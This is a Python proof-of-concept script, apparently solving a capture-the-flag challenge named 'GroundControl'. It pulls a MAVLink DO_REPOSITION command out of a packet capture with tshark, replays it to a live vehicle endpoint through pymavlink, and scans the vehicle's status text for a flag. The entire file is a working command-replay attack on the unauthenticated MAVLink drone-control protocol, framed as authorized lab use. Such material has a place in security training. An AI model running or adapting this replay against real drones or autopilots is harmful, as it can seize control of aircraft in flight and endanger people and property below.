#!/usr/bin/env python3
"""
GroundControl - public PoC (authorized lab use only).

Recover the cached DO_REPOSITION objective from the supplied pcap, then replay
that command on a live MAVLink vehicle and watch for the STATUSTEXT that carries
the flag. The public copy contains no hardcoded target address and no hardcoded
flag; the endpoint and optional pcap are arguments.

  # recover the target from a pcap only
  python3 groundcontrol-poc.py --pcap capture.pcap

  # replay the pcap target (or --x/--y/--z) on a live vehicle
  python3 groundcontrol-poc.py --endpoint tcp:127.0.0.1:14550 --pcap capture.pcap --duration 220

  # or supply the target directly
  python3 groundcontrol-poc.py --endpoint tcp:127.0.0.1:14550 --x 303194920 --y 354509880 --z 30.0

Requires: pymavlink (pip install pymavlink) and tshark for --pcap mode.
The default endpoint is a local simulator; for a real authorized target pass
--endpoint explicitly. This script sends a DO_REPOSITION and reads telemetry; it
does not arm, disarm, or change flight modes.
"""

import argparse
import binascii
import io
import re
import subprocess
import sys
import time

from pymavlink import mavutil

DEFAULT_X = 303194920
DEFAULT_Y = 354509880
DEFAULT_Z = 30.0
FLAG_RE = re.compile(r"HTB\{[^}\r\n]+\}")


def parse_pcap_target(path):
    """Return (x, y, z) from the first COMMAND_INT MAV_CMD_DO_REPOSITION in a pcap."""
    try:
        out = subprocess.check_output(
            ["tshark", "-r", path, "-T", "fields", "-e", "udp.payload"],
            stderr=subprocess.DEVNULL,
        )
    except Exception as exc:
        raise SystemExit(f"tshark failed for {path}: {exc}")

    payloads = []
    for line in out.splitlines():
        line = line.strip()
        if line:
            try:
                payloads.append(binascii.unhexlify(line))
            except Exception:
                pass
    if not payloads:
        raise SystemExit("no UDP payloads found in pcap")

    data = b"".join(payloads)
    mav = mavutil.mavlink.MAVLink(io.BytesIO(data), srcSystem=0, srcComponent=0)
    msgs = []
    pos = 0
    chunk = 65536
    while pos < len(data):
        msgs.extend(mav.parse_buffer(data[pos:pos + chunk]) or [])
        pos += chunk

    for msg in msgs:
        if msg.get_type() == "COMMAND_INT" and msg.command == 192:
            return msg.x, msg.y, msg.z
    raise SystemExit("no COMMAND_INT MAV_CMD_DO_REPOSITION (192) found in pcap")


def replay(endpoint, x, y, z, duration, timeout):
    master = mavutil.mavlink_connection(endpoint, source_system=255, source_component=190)
    print(f"connected: {endpoint}", flush=True)

    hb = master.recv_match(type="HEARTBEAT", blocking=True, timeout=timeout)
    if hb is None:
        raise SystemExit("no heartbeat from vehicle")
    print(
        f"heartbeat: sys={hb.get_srcSystem()} comp={hb.get_srcComponent()} "
        f"autopilot={hb.autopilot} base_mode={hb.base_mode} "
        f"custom_mode={hb.custom_mode} status={hb.system_status}",
        flush=True,
    )

    # Ask for the mission/parameters once; the live vehicle supplies them.
    master.mav.param_request_list_send(target_system=1, target_component=1)
    master.mav.mission_request_list_send(target_system=1, target_component=1)

    print(f"sending DO_REPOSITION: x={x} y={y} z={z}", flush=True)
    master.mav.command_int_send(
        target_system=1,
        target_component=1,
        frame=0,
        command=192,
        current=0,
        autocontinue=0,
        param1=-1.0,
        param2=0.0,
        param3=0.0,
        param4=0.0,
        x=x,
        y=y,
        z=z,
    )

    ack = master.recv_match(type="COMMAND_ACK", blocking=True, timeout=timeout)
    if ack is None:
        raise SystemExit("no COMMAND_ACK for DO_REPOSITION")
    print(f"ACK: command={ack.command} result={ack.result}", flush=True)
    if ack.result != 0:
        raise SystemExit(f"vehicle rejected the command (result={ack.result})")

    start = time.time()
    last_pos = 0.0
    found_flag = False
    while time.time() - start < duration:
        msg = master.recv_match(blocking=True, timeout=1)
        if msg is None:
            continue
        name = msg.get_type()
        if name == "STATUSTEXT":
            text = getattr(msg, "text", "") or ""
            print(f"STATUSTEXT severity={getattr(msg, 'severity', '?')}: {text}", flush=True)
            match = FLAG_RE.search(text)
            if match:
                print(f"[flag-like STATUSTEXT] {match.group(0)}", flush=True)
                found_flag = True
        elif name == "GLOBAL_POSITION_INT":
            lat = msg.lat / 1e7
            lon = msg.lon / 1e7
            alt = msg.alt / 1000.0
            if time.time() - last_pos >= 5:
                print(f"POS lat={lat:.7f} lon={lon:.7f} alt={alt:.2f}", flush=True)
                last_pos = time.time()
        elif name == "COMMAND_ACK":
            print(f"ACK: command={msg.command} result={msg.result}", flush=True)

    if not found_flag:
        print("no flag-like STATUSTEXT seen before the timeout", file=sys.stderr, flush=True)
        return 1
    return 0


def main():
    parser = argparse.ArgumentParser(description="GroundControl cached-objective replay (authorized lab use)")
    parser.add_argument("--endpoint", help="MAVLink endpoint, e.g. tcp:127.0.0.1:14550")
    parser.add_argument("--pcap", help="optional capture.pcap to recover the DO_REPOSITION target")
    parser.add_argument("--x", type=int, default=None, help="target lat int32 (x), default from pcap or 303194920")
    parser.add_argument("--y", type=int, default=None, help="target lon int32 (y), default from pcap or 354509880")
    parser.add_argument("--z", type=float, default=None, help="target altitude m, default 30.0")
    parser.add_argument("--duration", type=float, default=220.0, help="seconds to watch after the command")
    parser.add_argument("--timeout", type=float, default=5.0, help="socket/heartbeat timeout")
    args = parser.parse_args()

    if args.pcap:
        x, y, z = parse_pcap_target(args.pcap)
        print(f"pcap DO_REPOSITION target: x={x} y={y} z={z}", flush=True)
    else:
        x = args.x if args.x is not None else DEFAULT_X
        y = args.y if args.y is not None else DEFAULT_Y
        z = args.z if args.z is not None else DEFAULT_Z
        print(f"using target: x={x} y={y} z={z}", flush=True)

    if args.x is not None:
        x = args.x
    if args.y is not None:
        y = args.y
    if args.z is not None:
        z = args.z

    if not args.endpoint:
        if args.pcap:
            return 0
        parser.error("--endpoint is required unless --pcap is used alone")

    return replay(args.endpoint, x, y, z, args.duration, args.timeout)


if __name__ == "__main__":
    raise SystemExit(main())